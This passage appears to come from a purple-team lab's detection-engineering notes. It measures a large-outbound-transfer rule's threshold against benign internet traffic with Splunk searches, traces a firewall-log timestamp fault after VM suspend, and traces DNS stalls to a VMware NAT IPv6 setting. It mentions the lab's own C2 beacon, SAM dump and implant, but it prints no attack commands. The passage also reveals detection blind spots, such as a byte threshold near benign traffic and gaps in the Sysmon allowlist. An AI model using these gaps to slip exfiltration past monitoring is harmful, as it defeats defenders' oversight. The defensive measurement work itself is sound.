# v4 Coverage Matrix, part 4 - with steady internet, 4 to 26 December 2026

[The verdicts](coverage-matrix.md) · before: [part 3, the same attack again](coverage-matrix-3-step-7.md) · next: [part 5, after the runs](coverage-matrix-5-after-the-runs.md)

A second benign window, three faults of the lab itself and how they were found, and step 9, the last run.

## Step 8 benign window with internet - rule #15 measured, 4 Dec 2026

> **The first version of this section, committed as `7fa32f3`, is withdrawn.** It reported four
> false positives for `#15`, recommended a blanket RFC1918 exclusion and a 50 MB threshold, and
> named a "shipped rule gap" in forwarder traffic. All three were wrong and they had one cause:
> the ad-hoc query behind them did not carry the shipped rule's exclusions, which already cover
> `192.168.182.131:9997`, `192.168.182.150:1514` and `.135` / `.137` as destinations. That is the
> `#15` row of [the table of near-miss searches](coverage-matrix.md#marks) for the second time. The RFC1918
> exclusion would also have blinded the rule to this lab's own exfil, because the C2 and the SMB
> target (`.133`, `.138`) are RFC1918 addresses. It is left on the page rather than deleted, for
> the reason the other withdrawn readings in this file are. Everything below is the shipped search
> text with only the threshold removed.

Step 8 is the second benign window, with working egress on all three guests, and exists to measure
`#15`'s false-positive floor against real internet traffic - the condition the 6 November baseline
could not contain ([CASE-06](investigations/CASE-06-exfil-uncalibrated-threshold.md)).

**Internet fix applied first.** Two overlapping faults: the VMware NAT advertises an IPv6 ULA prefix
with no route out, and UDP/53 from the guests to the DC is lossy. Fixed with
`DisabledComponents = 0x20` by GPO, `Disable-NetAdapterBinding -ComponentID ms_tcpip6` on all three
hosts, and `8.8.8.8` as secondary DNS on SPIDERMAN and THEPUNISHER. Verified with `curl` on each
host. Windows Update stayed blocked by the `NoAutoUpdate=1` policy; a manual `UsoClient` scan did
not visibly start a download, so **Windows Update traffic is not in this window.**

> **Corrected 23 December.** The policy did not stay on. It was removed on all three hosts at about
> 23:55, in the last hour of this window, to let that traffic in, and the scan was repeated. The
> redirect was still in place on both workstations, and on the DC `UsoSvc`, which starts scans and
> downloads, was still disabled. No cumulative update was installed, by
> [the reading of 23 December](coverage-matrix-2-hardening.md#windows-update-frozen-11-nov-2026---declared-with-its-cost). That
> nothing was downloaded was not measured: the search made afterwards counted what the guests sent and
> not what they received.

> **Corrected 22 December.** The two faults are one, and this fix did not end it. With `natIp6Enable = 1`
> the VMware NAT service stops forwarding for a little over a minute in every five, for every guest
> measured, and that is what made UDP/53 look lossy. The replies are late rather than lost, and the
> delay is between the guests and the internet, not between the guests and the DC. The fix above took
> IPv6 off the Windows hosts and left it on in the NAT, so on 5 and 6 December the DC still had 39.7%
> and 30.0% of attempts without a timely reply. Repaired on the host on 22 December. See
> [that day's measurement](#the-dcs-dns-replies-arrive-late-and-the-nats-ipv6-is-the-reason---measured-22-dec-2026).

### Measurement 1 - the shipped rule, threshold removed, top 10 buckets

```spl
source="*conn.log*" NOT _raw="#*" earliest=-10h
| rex field=_raw "^(?P<ts>\S+)\t\S+\t(?P<orig_h>\S+)\t(?P<orig_p>\S+)\t(?P<resp_h>\S+)\t(?P<resp_p>\S+)\t(?P<proto>\S+)\t(?P<service>\S+)\t(?P<duration>\S+)\t(?P<orig_bytes>\S+)\t(?P<resp_bytes>\S+)"
| where orig_h!="-" AND (match(orig_h,"^192\.168\.182\.") OR match(orig_h,"^fd15:4ba5:5a2b:1008:")) AND NOT match(resp_h,"^192\.168\.182\.13[57]$") AND NOT (resp_h="192.168.182.131" AND resp_p="9997") AND NOT (resp_h="192.168.182.150" AND resp_p="1514")
| eval orig_bytes=if(orig_bytes="-",0,tonumber(orig_bytes))
| bucket _time span=10m
| stats sum(orig_bytes) as bytes_out dc(resp_h) as dests values(resp_p) as ports by _time orig_h
| eval mb_out=round(bytes_out/1024/1024,2)
| sort -bytes_out
| head 10
| table _time orig_h mb_out dests ports
```

**All ten rows are THEPUNISHER (`192.168.182.137`), 73.83 to 79.80 MB per bucket, ports 443 and 80.** That
is the Sliver beacon from step 7, still alive. Two consequences: the shipped rule at 10 MB fires on
every one of those buckets with a margin above 7x, and **THEPUNISHER is not benign in this
window**, so its traffic cannot be part of the floor.

### Measurement 2 - the same search with the C2 destination removed

Identical, plus `AND resp_h!="192.168.182.133"` in the `where`, and `head 15`.

| `_time` | `orig_h` | MB | dests |
| ------- | -------- | -- | ----- |
| 4 Dec 16:00 | `192.168.182.138` (SPIDERMAN) | **12.63** | 30 |
| 4 Dec 23:30 | `192.168.182.135` (HYDRA-DC) | 1.76 | 101 |
| 5 Dec 00:00 | `192.168.182.1` | 1.13 | 1 |
| 4 Dec 23:40 | `192.168.182.135` | 1.07 | 73 |
| 4 Dec 23:30 | `192.168.182.137` | 1.00 | 70 |
| 4 Dec 23:30 | `192.168.182.138` | 0.97 | 71 |

The remaining nine rows run down to 0.49 MB. Removing `.133` collapses THEPUNISHER from 74-80 MB to
about 1 MB, which attributes the whole beacon volume to that one destination. The four buckets the
withdrawn reading called false positives (SPIDERMAN 17:10 and 21:30, HYDRA-DC 19:30 and 21:40) are
absent from this output: the shipped exclusions remove them.

### Measurement 3 - attributing the one bucket above 10 MB

```spl
source="*conn.log*" NOT _raw="#*" earliest="12/04/2026:16:00:00" latest="12/04/2026:16:10:00"
| rex field=_raw "^(?P<ts>\S+)\t\S+\t(?P<orig_h>\S+)\t(?P<orig_p>\S+)\t(?P<resp_h>\S+)\t(?P<resp_p>\S+)\t(?P<proto>\S+)\t(?P<service>\S+)\t(?P<duration>\S+)\t(?P<orig_bytes>\S+)\t(?P<resp_bytes>\S+)"
| where orig_h="192.168.182.138" AND NOT match(resp_h,"^192\.168\.182\.13[357]$") AND NOT (resp_h="192.168.182.131" AND resp_p="9997") AND NOT (resp_h="192.168.182.150" AND resp_p="1514")
| eval orig_bytes=if(orig_bytes="-",0,tonumber(orig_bytes))
| stats sum(orig_bytes) as bytes count as conns by resp_h resp_p
| eval MB=round(bytes/1024/1024,2)
| sort -bytes
| head 10
```

| `resp_h` | port | bytes | conns | MB |
| -------- | ---- | ----- | ----- | -- |
| **`20.209.97.107`** | 443 | **13,150,667** | 3 | 12.54 |
| `48.209.109.33` | 443 | 16,567 | 4 | 0.02 |
| `95.101.23.81` | 443 | 14,623 | 8 | 0.01 |

One external address, three connections, 99% of the bucket. **It is the same address the before-run
attributed its false positive to**: `20.209.97.107:443`, 13,091,342 bytes on THEPUNISHER on 6
November (see the `#15` cell above). Two hosts, four weeks apart, near-identical volume to one
Microsoft address: a recurring service upload, not attacker traffic.

**Process not nameable - checked 5 Dec 2026.** `index=main sourcetype=XmlWinEventLog EventCode=3
DestinationIp="20.209.97.107"` returns zero rows for SPIDERMAN, for THEPUNISHER, and with no host
filter at all, over the full 1 Nov to 5 Dec range. This is not a missing query, it is the Sysmon
config: `config/sysmonconfig.xml:270-366` logs `EventCode=3` as an allowlist (`C:\Users`,
`C:\ProgramData`, `C:\Windows\Temp`, `C:\Temp`, and a named list of LOLBins and tools), not a
default-log policy. Nothing running from `C:\Windows\System32` - which is where `svchost.exe`
runs - matches any of those conditions, so any such process is never logged regardless of what it
is. `svchost.exe` hosting Delivery Optimization, Windows Update, or a telemetry uploader is a
plausible guess given the destination and traffic shape, **not a finding** - no evidence here
names the actual process. `OneDrive.exe` would have matched the allowlist (it runs under
`C:\Users\...`), and SPIDERMAN's own `EventCode=3` data for that account was pulled for this check:
it has plenty of Azure/CDN destinations, none of them `20.209.97.107`, which rules OneDrive out
without naming what remains. The destination is attributed;
the process behind it is not nameable from this telemetry, and will not become nameable without a
network-layer capture (Zeek `conn.log`, already how the byte count itself was attributed) or a wider
Sysmon include rule, which is a configuration change, not a query.

> **Named, 28 December 2026, by a query.** It was Defender, uploading a file it had no verdict on. Event `2050` in the
> Defender channel reads 16:02:55 on SPIDERMAN and names `svc_update.exe`, the implant of the escalation chain. So this
> is not a benign source, and "not attacker traffic" above holds only for who sent it. The same event sits beside
> [all four of these uploads](coverage-matrix-5-after-the-runs.md#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft). The reading of the threshold below
> stands: volume still cannot tell this upload from a small exfiltration.

### What this measures

| Quantity | Value | Source |
| -------- | ----- | ------ |
| Benign floor, everything except one source | at most 1.76 MB per 10 min | Measurement 2 |
| ~~Benign outlier, recurring~~ [Defender uploading implants](coverage-matrix-5-after-the-runs.md#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft) (28 Dec 2026) | 12.5 to 12.63 MB per 10 min, one Azure address, 3 connections | Measurement 3, 6 Nov cell |
| Lowest measured true positive | **14.3 MB** - the 6 Nov IPv4 exfil from `.137`, ports 80, 138, 443, 8080 | `#15` cell above |
| C2 beacon | 73.83 to 79.80 MB per 10 min | Measurement 1 |

**The threshold is not moved, and the data is why.** The recurring benign outlier (12.63 MB) and the
lowest true positive (14.3 MB) are 1.7 MB apart. A threshold that clears the outlier with any
margin - 25 MB, the 50 MB first proposed - **stops the rule firing on the IPv4 exfil**, which is a
detection regression bought to silence one row. A threshold inside the 1.7 MB gap has no margin on
either side. Volume alone cannot separate this benign upload from a small exfil; the destination can
(one Microsoft address over three connections, against an exfil on port 8080), which is the triage rule
CASE-06 states: attribute the destination before judging a row. `#15` stays at 10 MB, and its
measured false-positive profile is **one recurring source, seen once in this window and once on 6
November.**

### Limits of this window

- **About ten hours of one day.** The floor is a lower bound, not a distribution.
- **No Windows Update, no browsing session on THEPUNISHER.** The before-run's other two traffic
  classes were not exercised, so a Windows Update upload burst is untested.
- **THEPUNISHER carries a live implant**, so its egress is measured with `.133` excluded as a
  destination, which is a different search from the shipped one.
- **`192.168.182.1`** (the VMnet8 host adapter, the analyst's browser to Splunk Web on `.131:8000`)
  is counted by the rule. 1.13 MB at most, so it affects no threshold; it is an allowlist
  candidate only if it ever grows.
- **The 10-hour window's historical lookback reaches back into step 7, in Zeek's data even though
  not in wall-clock time - checked 5 Dec 2026.** Step 7 (the after-run, including Phase 9b's SAM
  dump at 15:47 and Phase 10's scheduled task, Splunk hit 18:17:16) ran, and Phase 10's own Defender
  remediation completed (18:48-18:49, see the Phase 10 section above) **before** the internet fix:
  the GPO component, read directly off HYDRA-DC, was created at 22:31:45. **Those two timestamps
  are not on the same scale, and an earlier version of this bullet compared them as if they were.**
  Measured 6 Dec 2026: HYDRA-DC runs `FLE Standard Time` (UTC+2) and THEPUNISHER runs
  `Central Europe Standard Time` (UTC+1), while `(Get-Date).ToUniversalTime()` on the two agrees to
  the seconds between the two commands. The clocks are synchronised; only the displayed zone
  differs. In UTC the comparison is GPO creation at **20:31:45** against Defender remediation at
  **17:48-17:49**, a gap of about two and three quarter hours rather than the four it looked like
  in local time. The ordering is unchanged and that is what the bullet rests on: step 7 ran under
  the same broken-internet condition as the 6 November before-run, and there is no
  network-condition confound between the before and after columns.

  **This is a general hazard, not a detail of this bullet.** Any comparison in this matrix that
  puts a HYDRA-DC local timestamp beside a workstation local timestamp is an hour out, in the
  direction that makes the DC look later. The DC's zone is already on the build list as an item to
  fix; until it is, cross-host reasoning here should be done in UTC.
  What step 8's `earliest=-10h` query does is look *backward* from the evening it ran, which is why
  Phase 9b/10's execution window (15:47 onward) falls inside the same 10-hour span as the benign
  measurement - the two were not happening at the same real time, the later query's lookback simply
  covers the earlier period's Zeek data too. "THEPUNISHER carries a live implant" still means its
  non-`.133` traffic in that earlier part of the window could in principle include attacker activity,
  not just an idle beacon - the `.133` exclusion is a destination filter and holds regardless of
  timing: the hive downloads and the implant upload both travel the Sliver mTLS channel to `.133`,
  which measurement 2 already removes. What is not separately verified is that `OneDriveUpdater.exe`
  (Phase 10's dropped implant, `AtLogOn` trigger) never ran and beaconed to some other address before
  Defender removed it at 18:48 - if it did, and if it called home anywhere other than `.133`, that
  traffic would be sitting uncounted inside the "benign" floor rather than excluded from it. Given the
  task never saw a logon event before removal, this is considered unlikely rather than ruled out.

### What changed in the repository

Nothing in `search =`. The `description` of `#15` said the threshold was a placeholder and told the
reader to expect Windows Update and browser false positives; it now states the measurement above.
The live instance is deployed by hand and keeps the old description text until redeployed, which
changes no behaviour.

| Cell | Before-run | Step 8 | Mark |
| ---- | ---------- | ------ | ---- |
| `#15` Large Outbound Transfer | fires on both exfils, one false positive on a placeholder threshold | threshold measured and kept at 10 MB; one recurring ~~benign~~ source, 12.6 MB, 1.7 MB below the lowest true positive ([Defender uploading implants](coverage-matrix-5-after-the-runs.md#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft), 28 Dec 2026); attribution required | M |

## The firewall log wrote the right events at the wrong time - measured 15 Dec 2026

The three Windows guests were suspended on 6 December and resumed on 15 December. On resume, two of
them wrote current events into `pfirewall.log` stamped with a base nine days old, while their
operating-system clocks were correct. The events were real, the ordering was right, and every
timestamp was wrong by a constant.

### What was measured

SPIDERMAN, watched across four readings of file size against the record each write appended:

| Written at | Record stamped | Offset |
| ---------- | -------------- | ------ |
| 15 Dec 15:02:19 | 6 Dec 09:45:48 | 9d 5h 16m 31s |
| 15 Dec 15:17:19 | 6 Dec 10:00:48 | 9d 5h 16m 31s |
| 15 Dec 15:18:44 | 6 Dec 10:02:07 | 9d 5h 16m 31s |

**Stable to the second.** The stamps also advanced at real-time rate: 15m 0s of record time per
15m 0s of wall clock, then 1m 19s against 1m 25s, the six-second difference being flush lag.
HYDRA-DC showed the same fault with an offset of 9d 6h 10m 11s. THEPUNISHER's file did not grow at
all while it was watched, so it is undetermined rather than cleared.

> **Settled 23 December.** THEPUNISHER had the fault as well, and was writing before its reboot: 28 of its
> records reached the index that afternoon, between 14:43 and 15:52, 9d 7h 22m behind
> ([the lag by host and day](#which-days-this-reaches-and-which-it-does-not)).

> **Corrected 22 December.** The third row is wrong by six seconds: 15:18:44 less 10:02:07 is 9d 5h 16m
> **37s**, so the offset was not stable to the second. And the six seconds are not flush lag. Security
> `4616` shows SPIDERMAN's clock corrected by **+5.205 s** at 15:18:30, between the second and third
> readings, and the log did not follow it; that accounts for them within the second the log keeps. That
> is the mechanism this section leaves open, caught in the act; [the 22 December
> section](#the-fifteen-seconds-are-in-the-log-not-in-a-clock) has the rest.

The two offsets differ by **53m 40s**. That is consistent with the two guests having been suspended
at different moments, each log anchored to its own; it is not proof of that, since the suspend times
were not recorded.

> **Corrected 23 December.** HYDRA-DC's offset is eighteen minutes too long: it set the last record in
> the file, written at 15:05:39 (UTC+1), against the clock at 15:24:01. Its log was **9d 5h 52m**
> behind, and the two differ by about **35 minutes**. Nor is that the gap between two suspends. Each lag
> is the sum of the clock corrections since that host's own boot, and the two had booted about three
> hours apart on 6 December. See [the lag by host and
> day](#which-days-this-reaches-and-which-it-does-not).

The clocks themselves were correct. `[DateTime]::UtcNow`, read on all three within a minute, returned
`14:40:40`, `14:41:17` and `14:41:18`, agreeing with an external UTC reference. `Get-Date` on
SPIDERMAN read `15:20:47` while its log was stamping `10:00:48`.

### The mechanism is not established

Two candidates both fit every observation. The service may hold a time base computed at start and
add ticks to it. Or a buffer of log records may have survived the suspend in memory and be draining
in order, each new event displacing an older one. **Neither is asserted.** An earlier draft of this
section asserted the first, which was invention rather than measurement: a log writer would normally
read the clock per record.

> **Established 22 December, and it is the first.** The service holds a time base from its own start:
> the log runs behind by the sum of the clock corrections made since then. Security `4616` holds many of
> them and [not all](#which-days-this-reaches-and-which-it-does-not). The second candidate is refused
> twice over. On 22 December HYDRA-DC had no suspend at all, only two corrections of 9.457 and 5.793
> seconds, and its log fell that far behind, within what the log can resolve. And here, SPIDERMAN's lag
> stepped by six seconds between two readings at the moment its clock was corrected by 5.2, which a
> buffer draining in order would not do. SPIDERMAN's nine days here are the same arithmetic: seven hours
> of corrections on 6 December, then almost nine days at once when `vmtoolsd.exe` moved its clock
> forward on resume, while `mpssvc` kept counting from before. **The suspend is not the fault, it is
> only what makes the correction large.** The figures are in [the 22 December
> section](#the-fifteen-seconds-are-in-the-log-not-in-a-clock).

The practical point is that the two candidates do not differ in their remedy. A restart discharges
either, and `MpsSvc` cannot be restarted on its own because too much depends on it, so the remedy is
a reboot.

### The repair, and its verification

HYDRA-DC first, because the workstations depend on it for DNS and authentication, then both
workstations. The Splunk, sensor and Wazuh guests were deliberately left running so that they could
record the verification. Nothing else was changed: in particular a `w32tm` resynchronisation of the
DC was planned and **cancelled**, because
[the DC's hour is a time zone and not a skew](coverage-matrix-2-hardening.md#the-instrument-that-works-is-on-the-sensor-not-the-host)
and the resynchronisation would have moved a correct clock.

| Stage | Result |
| ----- | ------ |
| HYDRA-DC, after reboot | `2026-12-15 16:50:20 DROP UDP 192.168.182.2 ... 53 ... RECEIVE`, current date, UTC+2 local as configured |
| SPIDERMAN, 445 control from THEPUNISHER | five records, `2026-12-15 15:59:45` through `16:00:00`, `sport 49767`, sequence `378537247` on all five |
| Splunk, 30 min window, all three hosts | HYDRA-DC 239, SPIDERMAN 7, THEPUNISHER 13, newest stamps `15:55:36`, `16:00:00`, `16:03:12` |

The chain is closed end to end: host writes the correct time, forwarder reads it, index places it
correctly. THEPUNISHER began writing after its reboot, which settles its undetermined state as well.
**Corrected 23 December:** it had been writing before the reboot too, with the same fault.

### What was not wrong

**There was no ingestion failure.** While this fault was being traced, the gap was read as a third
appearance of the forwarder-wedge pattern this repository documents twice already
([`config/README.md:138`](../config/README.md), and the NDR sensor on 30 October). That reading was
wrong and is recorded here so it is not re-derived. Dividing each log's size by its own measured
record length accounts for what the index holds: HYDRA-DC 358,434 bytes against 3,580 records at 100
bytes each, THEPUNISHER 59,351 against 610 at 97, SPIDERMAN 49,062 against 432 at 114 with IPv6
records lengthening the average. The forwarders had read essentially everything on disk. The data was
arriving the whole time; a query bounded by `earliest=-6h` could not see it because it was landing
nine days in the past.

> **Added 23 December.** That pattern did return a week later, on THEPUNISHER, and that time it was
> [an ingestion failure](#thepunisher-sent-no-windows-logs-for-eight-hours-and-seven-alerts-went-unanswered---22-dec-2026):
> the Windows log input had failed to start, as it had in October.

### The caveat this leaves behind

If this fault has occurred before - and the lab suspends guests routinely - then timestamps
throughout these logs are suspect, not only the ones written on 15 December. **Any firewall timestamp
in this matrix that is not corroborated by a second instrument should be read as uncertain.** Measured
since, on 23 December: [the lag by host and day](#which-days-this-reaches-and-which-it-does-not).

Two load-bearing dates survive that test and are worth naming. Phase 11's host-side records are
corroborated by Zeek
[packet for packet](coverage-matrix-3-step-7.md#two-instruments-measured-15-december-agreeing-packet-for-packet), from a sensor
whose clock was never in question. The 10 November origin of the log is corroborated by filesystem
metadata on the adjacent `pfirewall.log.old`, which the service does not write.

> **Confirmed 22 December, from the other side.** The sensor's clock was checked that day against a
> five-minute signal and did not move, while the DC's firewall log fell [fifteen seconds
> behind](#the-fifteen-seconds-are-in-the-log-not-in-a-clock) its own corrected clock. The phase 11
> records are firmer still: the same arithmetic predicts **zero** lag for them, because SPIDERMAN
> rebooted after its last correction of 4 December and before the phase ran.

### Two gaps in the detection estate, from one fault

**`#6` was right for a reason wider than it knew.** This matrix argues that excluding
`KRB_AP_ERR_SKEW` would suppress a real signal, and lists "a VM paused and resumed" among the causes
worth keeping. This fault is exactly that case - and it produced **no Kerberos error at all**, because
the clocks were fine and only a control log was wrong. The argument for keeping `0x25` holds; what it
does not cover is a pause-and-resume that corrupts timestamps without touching authentication. Nothing
in the estate watches for that.

**`Purple - Telemetry Gap` cannot see this class of fault**, and for a structural reason rather than a
tuning one. Its gate compares the staleness of a host's Windows channels against its other feeds, at
**host** granularity. A single input that dies, or writes the wrong time, while the rest of the host
flows normally is invisible to it. Here it would not have fired under any tuning: nothing was stale.
What the estate needs is a per-host, per-channel list of expected inputs, which is now owed twice over.

## The DC's DNS replies arrive late, and the NAT's IPv6 is the reason - measured 22 Dec 2026

The [15 December entry on default inbound Block](coverage-matrix-2-hardening.md#default-inbound-block-applied---and-nothing-broke-that-these-checks-could-see)
left two things open: the rate at which the DC's firewall drops DNS replies, and whether those drops
cost anything. Both are answered here, and following the delay behind them led to its cause.

**48% of the DC's outbound DNS attempts had no reply within about ten seconds, and 95% of the missing
replies did arrive, between 10 and 79 seconds after the query.** The firewall drops two thirds of the
late replies and leaves the timely ones alone, so the drops are a symptom, they cost nothing, and no
allow rule is needed.

**The cause is one setting on the host.** With `natIp6Enable = 1` the VMware NAT service stopped
forwarding for a little over a minute in every five, for every guest measured and for TCP as well as
DNS. With `natIp6Enable = 0` the stalls stopped. The two faults recorded on 6 November, an IPv6 prefix
with no route out and a lossy UDP/53, are therefore one: the first causes the second.

### What was measured

The window for the DC's own traffic is 22 December, 16:40 to 17:45 (UTC+1). It covers the cold boot of
HYDRA-DC, whose DNS service started at 16:46:06. The host's VPN was off before the guests were started.
Two instruments: Zeek's `conn.log`, one row per flow, and the DC's `pfirewall.log`, one record per
dropped packet.

Configuration read on HYDRA-DC the same day: forwarder `192.168.182.2` with `Timeout 3` and
`UseRootHint True`; recursion with `Timeout 8`, `RetryInterval 3`, `AdditionalTimeout 4`. The DC
therefore asks the forwarder first and walks the root servers itself when the forwarder is silent for
three seconds.

**A late reply has a row of its own.** Zeek closes a DNS flow after about ten seconds of silence, so a
reply that comes later opens a new flow with `orig_pkts = 0`. (`dns_session_timeout` is 10 sec by
default; the sensor's own setting was not read, and the shortest lag observed is 10.01 s.) Each such
row was paired with the latest earlier query to the same server from the same port.

| On the wire, from the DC to any server on UDP/53 | Flows |
| ------------------------------------------------ | ----- |
| Answered within 1 s | 493 |
| Answered in 1 to 3 s | 38 |
| Answered in more than 3 s | 65 |
| Answered, duration not recorded | 1 |
| **No reply before the flow closed, about 10 s** | **561 of 1,158, 48.4%** |
| Late replies, each in a flow of its own | 540 |

**535 of the 540 late replies pair with a query that had gone unanswered.** Three pair with a query
that already had its answer, and two have no query in the window.

### What the firewall did, reply by reply

| Reply | Seen by Zeek | Dropped by the DC |
| ----- | ------------ | ----------------- |
| Timely | 597 | **1**, in a flow with one query and two replies |
| Late | 540 | **358** |

**The rate owed since 15 December is 359 dropped records against 1,137 replies, 32%.** It is not a
loss rate. Of the 358, 357 have their query in the window, and the soonest of them came 10.28 s after
it, past both the 3 s forwarder timeout and the 8 s recursion timeout, so the DC had stopped waiting.
Whether `AdditionalTimeout` stretches that to 12 s was not checked; if it does, only drops between
10.28 and 12 s are in question, against a median of 44 s before 17:25 and 34 s after.

Three things separately rule the firewall out as the cause of the delay:

1. **The replies are already late on the wire**, at the sensor, whatever the DC then does with them.
2. **It leaves timely replies alone**, one record against 597.
3. **The fault is older than the control.** The DC's default inbound action was `Allow` until
   10 November. On the five days with data before that, 60% of its IPv4 attempts went unanswered.

**Both readings offered on 15 December were half right.** The first is right that answers are lost to
the resolver and wrong that the firewall loses them. The second is right that the drops are harmless.
Whether another server had already supplied the same answer was not measured per name, and does not
decide it: the DC had stopped waiting either way.

### It stalls on a five-minute cycle

By the minute in which the attempt was made, modulo five:

| Minute mod 5 | Attempts | Answered within 1 s | No reply in about 10 s |
| ------------ | -------- | ------------------- | ---------------------- |
| 0 | 74 | 68 | 6 |
| **1** | **532** | 82 | **407** |
| **2** | **457** | 249 | **147** |
| 3 | 61 | 61 | 0 |
| 4 | 34 | 33 | 1 |

In minutes 3, 4 and 0 the DC's DNS is healthy: 96% of attempts are answered within a second. In
minutes 1 and 2, 56% get nothing in time, and 554 of the 561 unanswered attempts fall there.

So do 85% of all attempts, but that burst is an effect and not the trigger. Minute 0, in which the
stall begins, holds 74 attempts, close to the quiet minutes and nowhere near the 532 that follow. An
unanswered attempt is retried against another server, and that is where the rest come from.

**This is why spot checks kept disagreeing.** Of fifteen lookups run by hand on the DC, fourteen
returned in 0.03 to 0.25 s and one in 1.12 s, in the same hour in which half the attempts went
unanswered. Only their duration was recorded, not their answer. The 6 November comparison in
[`README.md`](README.md), Kali answered in 11 ms while the Windows hosts timed out, rests on probes of
the same kind and may have compared two moments rather than two systems.

### The other guests stall in the same minutes

UDP/53 attempts from each guest to any server but the DC, 1 November to 22 December. A minute counts
as stalled when five or more of the DC's own attempts in it went unanswered, so the DC's row would be
circular and is left out:

| Guest | No reply, other minutes | No reply, stalled minutes |
| ----- | ----------------------- | ------------------------- |
| THEPUNISHER | 86 of 427, 20% | 50 of 95, **53%** |
| SPIDERMAN | 57 of 697, 8% | 130 of 194, **67%** |
| `wazuh-vm`, Linux | 124 of 445, 28% | 126 of 266, **47%** |
| `192.168.182.151`, the sensor by elimination, Linux | 789 of 5,358, 15% | 606 of 1,606, **38%** |

**So the fault is not the DC's, and it is not Windows'.** Nor is it DNS alone. On 22 December from
16:50 to 19:05, in minute 1 of the cycle, 15 of 79 TCP flows to the internet had no reply, against
none of 174 in minutes 3 and 4. For DNS in the same window it was 383 of 520 against none of 934.

### The host does not stall

[One script](#the-test) ran on the host and on HYDRA-DC at the same time: a random name looked up at
`8.8.8.8` about three times a second, for eleven minutes.

| Minute (UTC) | Host, over 1 s | HYDRA-DC, over 1 s |
| ------------ | -------------- | ------------------ |
| 17:51 | 0 of 169 | 4 of 11 |
| 17:56 | 0 of 169 | **5 of 5** |
| 18:01 | 0 of 143 | **5 of 5** |
| Whole run | 5 of 1,836, longest 1.1 s | 25 of 1,227, longest 12.6 s |

A stalled lookup runs into the client's own limit of about 12 s, which is why so few complete in those
minutes. The host reaches the same server over the same uplink but not through the NAT, so the uplink
is not at fault. Zeek had seen the DC's queries on the wire during earlier stalls, so the virtual
switch was carrying traffic. What is left is the NAT service.

### The cause, with all four combinations tried

The file is `C:\ProgramData\VMware\vmnetnat.conf` on the host, VMware Workstation 25.0.0 build
24995812. The same test ran on HYDRA-DC each time, and the NAT service was restarted before each of
the last three runs:

| `natIp6Enable` | `[dns] autodetect` | Over 1 s | Stalled minutes (UTC) |
| -------------- | ------------------ | -------- | --------------------- |
| 1 | 1, as found | 25 of 1,227 | 17:51, 17:56, 18:01 |
| **0** | 0, with `8.8.8.8` and `1.1.1.1` named | 1 of 1,839 | **none**, three were due |
| 1 | 0, with the same two named | 17 of 1,343 | 18:26, 18:31, 18:36 |
| **0** | 1, **the state it was left in** | **0 of 1,843** | **none**, two were due |

**`natIp6Enable` decides it and `autodetect` does not.** Nor was it the restart, which came before
both a clean run and a stalled one.

### What sets it off

From 16:50 to the end of the last test, one address sent IPv6 to the internet:
`fd15:4ba5:5a2b:1008:3313:ec2:a55c:e33e`, over TCP to port 80 on twelve addresses, the listed ones in
`2620:2d:4000:1::` and `2620:2d:4002:1::`, which is Canonical's range. It starts at second 47 of the
five-minute cycle by the sensor's clock, and the stall starts at second 47 or 48 by the DC's. The DC's
clock [fell up to thirteen seconds behind](#the-fifteen-seconds-are-in-the-log-not-in-a-clock) between
its corrections that evening, so which comes first within the minute is not claimed. The count is
firmer: 32 cycles passed with the NAT's IPv6 on, and the address appears in 32.

That is the shape of NetworkManager's connectivity check, which runs every 300 seconds by default and
which Ubuntu points at an HTTP address. **Neither the guest nor the process was identified**, so the
trigger is known by its timing and its destination, not by name.

### The repair, and what it changes

`natIp6Enable = 0` since 22 December, 19:42 (UTC+1). It is the only line changed. The file as found is
kept beside it as `vmnetnat.conf.original`.

- **The NAT no longer advertises `fd15:4ba5:5a2b:1008::/64`**, so any path between guests over that
  prefix ends when their addresses lapse. A dual-stack run would need the setting back, and the stall
  would come back with it.
- **The setting is on the host, outside every snapshot.** A VMware upgrade or a reset of the virtual
  networks may undo it, so it belongs in the pre-flight of any run that needs the internet.
- **The evidence is short.** Five stalls were due in the two clean runs and none came. That is
  twenty-two minutes, not a day.

### It was there on every day with data

The same classification over whole days, from 1 November, for the DC's IPv4 attempts:

| Day | Attempts | No reply in about 10 s | Late replies |
| --- | -------- | ---------------------- | ------------ |
| 2 Nov | 3,587 | 51.7% | 1,788 |
| 3 Nov | 11,135 | 65.6% | 7,035 |
| 6 Nov | 7,467 | 60.3% | 4,087 |
| 7 Nov | 930 | 62.2% | 575 |
| 9 Nov | 4,274 | 54.0% | 2,293 |
| 10 Nov | 4,778 | 56.1% | 2,460 |
| 11 Nov | 2,299 | 64.0% | 1,181 |
| 13 Nov | 282 | 43.6% | 117 |
| 24 Nov | 632 | 14.4% | 96 |
| 3 Dec | 1,512 | 40.1% | 587 |
| 4 Dec | 8,229 | 27.9% | 2,171 |
| 5 Dec | 1,917 | 39.7% | 746 |
| 6 Dec | 826 | 30.0% | 245 |
| 15 Dec | 1,721 | 31.2% | 515 |
| 22 Dec, to 17:45 | 1,158 | 48.4% | 540 |

Over all fifteen days, 25,916 of 50,747 attempts had no timely reply, and 24,436 late replies were
seen. The differences between days are not read as a trend.

**The table counts IPv4 only.** Over the same period HYDRA-DC also sent 72,571 DNS attempts over IPv6,
from `fd15:4ba5:5a2b:1008:d003:b3ab:80f9:55bb`, and not one was answered.

- **Both measured runs were taken with this fault present**: the before-run on 6 November, and the
  after-run and step 8 on 4 December. No cell has been re-examined for it.
- **The 4 December fix did not reach it.** That fix took IPv6 off the Windows hosts and gave the
  workstations a second resolver. The NAT kept IPv6 on, and on 5 and 6 December the DC still had 39.7%
  and 30.0% of attempts without a timely reply.
- **The VPN is not the cause.** It was off on 4 to 6 December and on 22 December, and on for part of
  15 December. All of those days sit inside the same range.
- **The cause itself was shown on 22 December only.** The earlier days carry the same late replies, and
  the NAT was advertising the same prefix in November and on 6 December, but the five-minute cycle was
  not tabulated for them.

### The fifteen seconds are in the log, not in a clock

Pairing one packet on both instruments also measures the offset between them. The firewall log keeps
whole seconds, so a single pair bounds the offset to one second, and many pairs narrow it. The brackets
below assume the log truncates; if it rounds, both rows move by half a second and the step between them
does not change:

| Pairs | Sensor minus DC firewall log |
| ----- | ---------------------------- |
| up to 17:16 | between -0.25 and +0.14 s |
| from 17:31 | between +14.5 and +15.2 s |

The step between the two rows is **between 14.35 and 15.40 s**. Security `4616` on HYDRA-DC records two
clock corrections in that gap, both by `vmtoolsd.exe`: **+9.457 s** at 17:22:43 and **+5.793 s** at
